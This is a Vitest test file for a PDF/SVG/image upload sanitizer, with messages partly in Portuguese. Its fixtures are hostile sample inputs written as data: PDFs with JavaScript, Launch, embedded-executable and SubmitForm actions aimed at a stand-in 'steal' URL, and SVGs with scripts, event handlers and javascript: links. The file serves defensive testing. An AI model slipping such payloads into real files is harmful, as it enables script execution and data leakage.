import { describe, it, expect } from "vitest";
import { sanitizePdf, sanitizeSvg, sanitizeFile } from "./file-sanitizer";
import fs from "fs";
import path from "path";

// Complete, metadata-free, white 1×1 fixtures generated from raw pixels with sharp.
const png = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAACXBIWXMAAAPoAAAD6AG1e1JrAAAADElEQVQImWP4//8/AAX+Av5Y8msOAAAAAElFTkSuQmCC",
  "base64"
);
const jpeg = Buffer.from(
  "/9j/2wBDAAYEBQYFBAYGBQYHBwYIChAKCgkJChQODwwQFxQYGBcUFhYaHSUfGhsjHBYWICwgIyYnKSopGR8tMC0oMCUoKSj/2wBDAQcHBwoIChMKChMoGhYaKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCj/wAARCAABAAEDASIAAhEBAxEB/8QAFQABAQAAAAAAAAAAAAAAAAAAAAj/xAAUEAEAAAAAAAAAAAAAAAAAAAAA/8QAFAEBAAAAAAAAAAAAAAAAAAAAAP/EABQRAQAAAAAAAAAAAAAAAAAAAAD/2gAMAwEAAhEDEQA/AKpAB//Z",
  "base64"
);
function syntheticPdf(catalogEntries = "") {
  const stream = "BT /F1 12 Tf 72 720 Td (Synthetic fixture) Tj ET\n";
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R ${catalogEntries} >>`,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
    `<< /Length ${Buffer.byteLength(stream)} >>\nstream\n${stream}endstream`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
  ];
  let content = "%PDF-1.4\n";
  const offsets = objects.map((object, index) => {
    const offset = Buffer.byteLength(content);
    content += `${index + 1} 0 obj\n${object}\nendobj\n`;
    return offset;
  });
  const xref = Buffer.byteLength(content);
  content += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  content += offsets.map(offset => `${String(offset).padStart(10, "0")} 00000 n \n`).join("");
  content += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(content);
}

// ═══════════════════════════════════════════════════════════════════════════════
// FILE SANITIZER TESTS — Malicious file detection
// ═══════════════════════════════════════════════════════════════════════════════

describe("File Sanitizer", () => {

  describe("PDF Sanitization", () => {
    it("allows a normal PDF without threats", () => {
      const normalPdf = syntheticPdf();
      const result = sanitizePdf(normalPdf);
      expect(result.safe).toBe(true);
      expect(result.threats).toHaveLength(0);
      expect(result.fileType).toBe("PDF");
    });

    it("blocks PDF with JavaScript", () => {
      const maliciousPdf = syntheticPdf("/OpenAction << /S /JavaScript /JS (app.alert('XSS')) >>");
      const result = sanitizePdf(maliciousPdf);
      expect(result.safe).toBe(false);
      expect(result.threats.length).toBeGreaterThan(0);
      expect(result.threats[0]).toMatch(/JavaScript/i);
    });

    it("blocks PDF with Launch action", () => {
      const maliciousPdf = syntheticPdf("/OpenAction << /S /Launch /F (synthetic.exe) >>");
      const result = sanitizePdf(maliciousPdf);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/Launch/i);
    });

    it("blocks PDF with embedded executable", () => {
      const maliciousPdf = syntheticPdf("/Fixture << /Type /EmbeddedFile /F (payload.exe) >>");
      const result = sanitizePdf(maliciousPdf);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/executável/i);
    });

    it("blocks PDF with data: URI", () => {
      const maliciousPdf = syntheticPdf("/OpenAction << /S /URI /URI (data:text/html,<script>alert(1)</script>) >>");
      const result = sanitizePdf(maliciousPdf);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/URI|protocolo/i);
    });

    it("blocks PDF with SubmitForm action", () => {
      const maliciousPdf = syntheticPdf("/OpenAction << /S /SubmitForm /F (https://example.invalid/steal) >>");
      const result = sanitizePdf(maliciousPdf);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/formulário|submissão/i);
    });
  });

  describe("SVG Sanitization", () => {
    it("allows a normal SVG", () => {
      const normalSvg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" fill="red"/></svg>');
      const result = sanitizeSvg(normalSvg);
      expect(result.safe).toBe(true);
      expect(result.threats).toHaveLength(0);
    });

    it("blocks SVG with script tag", () => {
      const maliciousSvg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert("XSS")</script></svg>');
      const result = sanitizeSvg(maliciousSvg);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/script/i);
    });

    it("blocks SVG with event handler", () => {
      const maliciousSvg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><rect onload="alert(1)" /></svg>');
      const result = sanitizeSvg(maliciousSvg);
      expect(result.safe).toBe(false);
      expect(result.threats[0]).toMatch(/event handler/i);
    });

    it("blocks SVG with foreignObject", () => {
      const maliciousSvg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>');
      const result = sanitizeSvg(maliciousSvg);
      expect(result.safe).toBe(false);
      expect(result.threats.some(t => t.match(/foreignObject/i))).toBe(true);
    });

    it.each([
      '<image href="https://example.invalid/image.png"/>',
      '<image xlink:href="//example.invalid/image.png"/>',
      '<image href="data:image/png;base64,AA=="/>',
      '<a href="javascript:alert(1)"><rect width="1" height="1"/></a>',
      '<style>@import "https://example.invalid/style.css";</style>',
      '<rect style="fill:url(https://example.invalid/image.svg)"/>',
    ])("blocks external or active SVG references: %s", reference => {
      const result = sanitizeSvg(Buffer.from(
        `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">${reference}</svg>`
      ));
      expect(result.safe).toBe(false);
      expect(result.threats).toContain("SVG contém referência externa ou activa não permitida.");
    });
  });

  describe("General sanitizeFile", () => {
    it("allows a complete JPEG after bounded decoding", async () => {
      const result = await sanitizeFile(jpeg, "image/jpeg", "photo.jpg");
      expect(result).toEqual({ safe: true, threats: [], fileType: "image/jpeg" });
    });

    it("allows a complete PNG after bounded decoding", async () => {
      const result = await sanitizeFile(png, "image/png", "photo.png");
      expect(result).toEqual({ safe: true, threats: [], fileType: "image/png" });
    });

    it.each([
      [Buffer.from([0xFF, 0xD8, 0xFF, 0xE0]), "image/jpeg", "photo.jpg"],
      [png.subarray(0, 4), "image/png", "photo.png"],
      [png.subarray(0, 8), "image/png", "photo.png"],
      [png.subarray(0, 33), "image/png", "photo.png"],
      [png, "image/jpeg", "photo.jpg"],
      [jpeg, "image/png", "photo.png"],
      [png, "image/png", "photo.jpg"],
    ] as const)("rejects truncated images or incoherent MIME/extension (%s, %s, %s)", async (bytes, mime, filename) => {
      const result = await sanitizeFile(bytes, mime, filename);
      expect(result.safe).toBe(false);
      expect(result.threats.length).toBeGreaterThan(0);
    });

    it("allows CSV files without scanning", async () => {
      const csvBuffer = Buffer.from("name,value\ntest,123");
      const result = await sanitizeFile(csvBuffer, "text/csv", "data.csv");
      expect(result.safe).toBe(true);
    });

    it("scans PDFs for threats", async () => {
      const maliciousPdf = syntheticPdf("/OpenAction << /S /JavaScript /JS (synthetic) >>");
      const result = await sanitizeFile(maliciousPdf, "application/pdf", "report.pdf");
      expect(result.safe).toBe(false);
    });

    it("scans SVGs for threats", async () => {
      const maliciousSvg = Buffer.from('<svg><script>alert(1)</script></svg>');
      const result = await sanitizeFile(maliciousSvg, "image/svg+xml", "icon.svg");
      expect(result.safe).toBe(false);
    });
  });

  describe("Integration with routers.ts", () => {
    it("sanitizeFile is imported in routers.ts", () => {
      const routersCode = fs.readFileSync(path.join(__dirname, "routers.ts"), "utf-8");
      expect(routersCode).toMatch(/import.*sanitizeFile.*file-sanitizer/);
    });

    it("all upload endpoints call sanitizeFile", () => {
      const routersCode = fs.readFileSync(path.join(__dirname, "routers.ts"), "utf-8");
      const sanitizeCalls = (routersCode.match(/sanitizeFile\(/g) || []).length;
      expect(sanitizeCalls).toBeGreaterThanOrEqual(4); // 4 upload endpoints
    });

    it("all upload endpoints log to audit trail", () => {
      const routersCode = fs.readFileSync(path.join(__dirname, "routers.ts"), "utf-8");
      const logCalls = (routersCode.match(/logFileUpload\(/g) || []).length;
      expect(logCalls).toBeGreaterThanOrEqual(4);
    });

    it("blocked files throw BAD_REQUEST with threat description", () => {
      const routersCode = fs.readFileSync(path.join(__dirname, "routers.ts"), "utf-8");
      expect(routersCode).toMatch(/Ficheiro rejeitado por segurança/);
    });
  });
});
